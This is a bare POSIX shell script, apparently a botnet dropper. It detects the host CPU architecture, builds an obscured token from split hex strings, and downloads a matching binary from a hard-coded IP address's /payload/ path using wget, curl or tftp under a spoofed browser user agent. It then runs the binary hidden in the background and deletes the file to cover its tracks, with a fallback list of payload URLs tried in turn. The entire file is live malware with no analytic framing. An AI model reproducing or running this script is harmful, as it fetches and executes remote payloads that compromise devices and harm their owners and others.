#!/bin/sh

cd /tmp || cd /var/run || cd /mnt || cd /root || cd /

N=$(head -c 32 /dev/urandom 2>/dev/null | tr -dc 'a-z' | head -c 6)
[ -z "$N" ] && N=$(date +%s | md5sum 2>/dev/null | head -c 6)
[ -z "$N" ] && N="tmp$$"

ARCH=$(uname -m 2>/dev/null)
case "$ARCH" in
    x86_64|amd64)           ARCH="x86_64" ;;
    aarch64|arm64)          ARCH="aarch64" ;;
    armv7*|armv7l)          ARCH="armv7l" ;;
    armv6*|armv6l)          ARCH="armv6l" ;;
    armv5*|armv5l)          ARCH="armv5l" ;;
    armv4*|armv4l|arm)      ARCH="armv4l" ;;
    mips64*)                ARCH="mips64" ;;
    mips*)                  ARCH="mips" ;;
    mipsel*|mipsle*)        ARCH="mipsel" ;;
    ppc*|powerpc*)          ARCH="powerpc" ;;
    sh4*)                   ARCH="sh4" ;;
    i?86|i486|i586|i686)    ARCH="i686" ;;
    m68k*)                  ARCH="m68k" ;;
    s390x*)                 ARCH="s390x" ;;
    riscv64*)               ARCH="riscv64" ;;
    *)                      ARCH="" ;;
esac

_gi='1249d92a'
_ftgmq='b4ed70f3cc'
_ie='4abc'
_ps='3bc5'
_vtqo='0bef70b8'
_dorkl='f0d038e10a902'
_se='d555e7'
_fppb='019a'
_ts='e02c'
_ess='8d2'
T=$_gi$_ftgmq$_ie$_ps$_vtqo$_dorkl$_se$_fppb$_ts$_ess

fetch() {
    U="$1"; O="$2"
    if command -v wget >/dev/null 2>&1; then
        wget -q -U "$UA" -O "$O" "$U?t=$T" 2>/dev/null && return 0
    fi
    if command -v curl >/dev/null 2>&1; then
        curl -s -A "$UA" -o "$O" "$U?t=$T" 2>/dev/null && return 0
    fi
    if command -v tftp >/dev/null 2>&1; then
        H=$(echo "$U" | sed 's|http://||;s|/.*||')
        F=$(echo "$U" | sed 's|.*/||')
        tftp -g -r "$F" "$H" 2>/dev/null && mv "$F" "$O" 2>/dev/null && return 0
    fi
    return 1
}

try_run() {
    URL="$1"
    fetch "$URL" "$N" || return 1
    [ ! -f "$N" ] && return 1
    [ ! -s "$N" ] && { rm -f "$N" 2>/dev/null; return 1; }
    chmod +x "$N" 2>/dev/null
    ./"$N" </dev/null >/dev/null 2>&1 &
    PID=$!
    sleep 1
    if kill -0 $PID 2>/dev/null; then
        rm -f "$N" 2>/dev/null
        exit 0
    fi
    rm -f "$N" 2>/dev/null
    return 1
}

case "$ARCH" in
    i486) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/uv3f27kp8l" ;;
    i686) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/ke4d8thft6" ;;
    armv7l) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/w2kyz0qyl7" ;;
    i586) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/bnptm8sc5t" ;;
    mips) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/yxej6v19ww" ;;
    mipsel) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/513mx40qaj" ;;
    mips64) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/21f1jrz0sn" ;;
    x86_64) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/c0cmou5dau" ;;
    armv6l) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/d59wigqzki" ;;
    aarch64) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/vkxmqaj06b" ;;
    m68k) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/b2nermeofp" ;;
    mips64el) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/iwr19cd3dq" ;;
    powerpc) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/qei0hoyicb" ;;
    armv4l) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/tap3yxomgn" ;;
    armv5l) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/a9b2k1z1hk" ;;
    s390x) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/q3rpwpuhz7" ;;
    riscv64) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/84mvxxko7c" ;;
    i486|i586) PRIMARY="http://102.203.200.213:8182/payload/pyh1cz04s6mp/ke4d8thft6" ;;
    *) PRIMARY="" ;;
esac

UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Valve Steam Gamepad/1708467439 (SteamOS)"

FALLBACK="http://102.203.200.213:8182/payload/pyh1cz04s6mp/iwr19cd3dq http://102.203.200.213:8182/payload/pyh1cz04s6mp/qei0hoyicb http://102.203.200.213:8182/payload/pyh1cz04s6mp/tap3yxomgn http://102.203.200.213:8182/payload/pyh1cz04s6mp/a9b2k1z1hk http://102.203.200.213:8182/payload/pyh1cz04s6mp/q3rpwpuhz7 http://102.203.200.213:8182/payload/pyh1cz04s6mp/84mvxxko7c http://102.203.200.213:8182/payload/pyh1cz04s6mp/uv3f27kp8l http://102.203.200.213:8182/payload/pyh1cz04s6mp/ke4d8thft6 http://102.203.200.213:8182/payload/pyh1cz04s6mp/w2kyz0qyl7 http://102.203.200.213:8182/payload/pyh1cz04s6mp/bnptm8sc5t http://102.203.200.213:8182/payload/pyh1cz04s6mp/yxej6v19ww http://102.203.200.213:8182/payload/pyh1cz04s6mp/513mx40qaj http://102.203.200.213:8182/payload/pyh1cz04s6mp/21f1jrz0sn http://102.203.200.213:8182/payload/pyh1cz04s6mp/c0cmou5dau http://102.203.200.213:8182/payload/pyh1cz04s6mp/d59wigqzki http://102.203.200.213:8182/payload/pyh1cz04s6mp/vkxmqaj06b http://102.203.200.213:8182/payload/pyh1cz04s6mp/b2nermeofp"

if [ -n "$PRIMARY" ]; then
    try_run "$PRIMARY"
fi

for BIN in $FALLBACK; do
    [ "$BIN" = "$PRIMARY" ] && continue
    try_run "$BIN"
done
